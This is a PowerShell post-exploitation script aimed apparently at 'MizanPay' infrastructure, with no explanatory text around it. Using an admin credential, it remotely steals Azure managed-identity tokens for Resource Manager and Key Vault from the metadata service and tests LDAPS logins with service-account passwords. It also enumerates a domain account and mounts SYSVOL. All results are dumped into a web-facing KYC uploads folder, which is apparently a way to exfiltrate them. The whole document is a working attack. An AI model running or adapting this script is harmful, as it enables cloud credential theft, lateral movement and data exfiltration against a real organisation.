$ErrorActionPreference='Continue'; Set-Location C:\
$out='C:\inetpub\mizanpay\uploads\kyc\CUS-777777\ad'
$cr=New-Object PSCredential('MIZAN\adm.r.cruz',(ConvertTo-SecureString '<adm.r.cruz password set with net user>' -AsPlainText -Force))
$sb={
  param($out)
  $h=@{Metadata='true'}
  try { $c=Invoke-RestMethod -Headers $h -Uri 'http://169.254.169.254/metadata/instance/compute?api-version=2022-11-20' -TimeoutSec 10; ($c|ConvertTo-Json -Depth 6) | Set-Content "$out\imds_compute.json"; "COMPUTE OK" } catch { "COMPUTE ERR $($_.Exception.Message)" }
  try { $i=Invoke-RestMethod -Headers $h -Uri 'http://169.254.169.254/metadata/instance/network?api-version=2022-11-20' -TimeoutSec 10; ($i|ConvertTo-Json -Depth 6) | Set-Content "$out\imds_net.json"; "NET OK" } catch { "NET ERR $($_.Exception.Message)" }
  foreach($res in @(@('https://management.azure.com/','arm'),@('https://vault.azure.net','kv'))){
    $u='http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource='+[uri]::EscapeDataString($res[0])
    try { $t=Invoke-RestMethod -Headers $h -Uri $u -TimeoutSec 10; ($t|ConvertTo-Json) | Set-Content "$out\imds_tok_$($res[1]).json"; "TOK $($res[1]) OK len=$($t.access_token.Length)" } catch { "TOK $($res[1]) ERR $($_.Exception.Message)" }
  }
  "=== LDAPS"
  try { $l=New-Object System.DirectoryServices.Protocols.LdapConnection('dc01.corp.mizanchain.com:636'); $l.SessionOptions.SecureSocketLayer=$true; $l.AuthType='Basic'; $l.Credential=New-Object System.Net.NetworkCredential('MIZAN\svc_deploy','<svc_deploy password>'); $l.Bind(); "LDAPS_DEPLOY OK" } catch { "LDAPS_DEPLOY ERR $($_.Exception.Message)" }
  try { $l2=New-Object System.DirectoryServices.Protocols.LdapConnection('dc01.corp.mizanchain.com:636'); $l2.SessionOptions.SecureSocketLayer=$true; $l2.AuthType='Basic'; $l2.Credential=New-Object System.Net.NetworkCredential('MIZAN\svc_settle','<svc_settle password>'); $l2.Bind(); "LDAPS_SETTLE OK" } catch { "LDAPS_SETTLE ERR $($_.Exception.Message)" }
  "=== SAMR"
  cmd /c net user svc_deploy /domain 2>&1 | Select-Object -First 5
  "=== SYSVOL"
  cmd /c net use S: \\dc01.corp.mizanchain.com\SYSVOL /user:MIZAN\svc_deploy '<svc_deploy password>' 2>&1
  cmd /c dir S:\corp.mizanchain.com\Policies 2>&1 | Select-Object -First 8
}
Invoke-Command -ComputerName 10.10.1.10 -Credential $cr -ScriptBlock $sb -ArgumentList $out
"=== END"
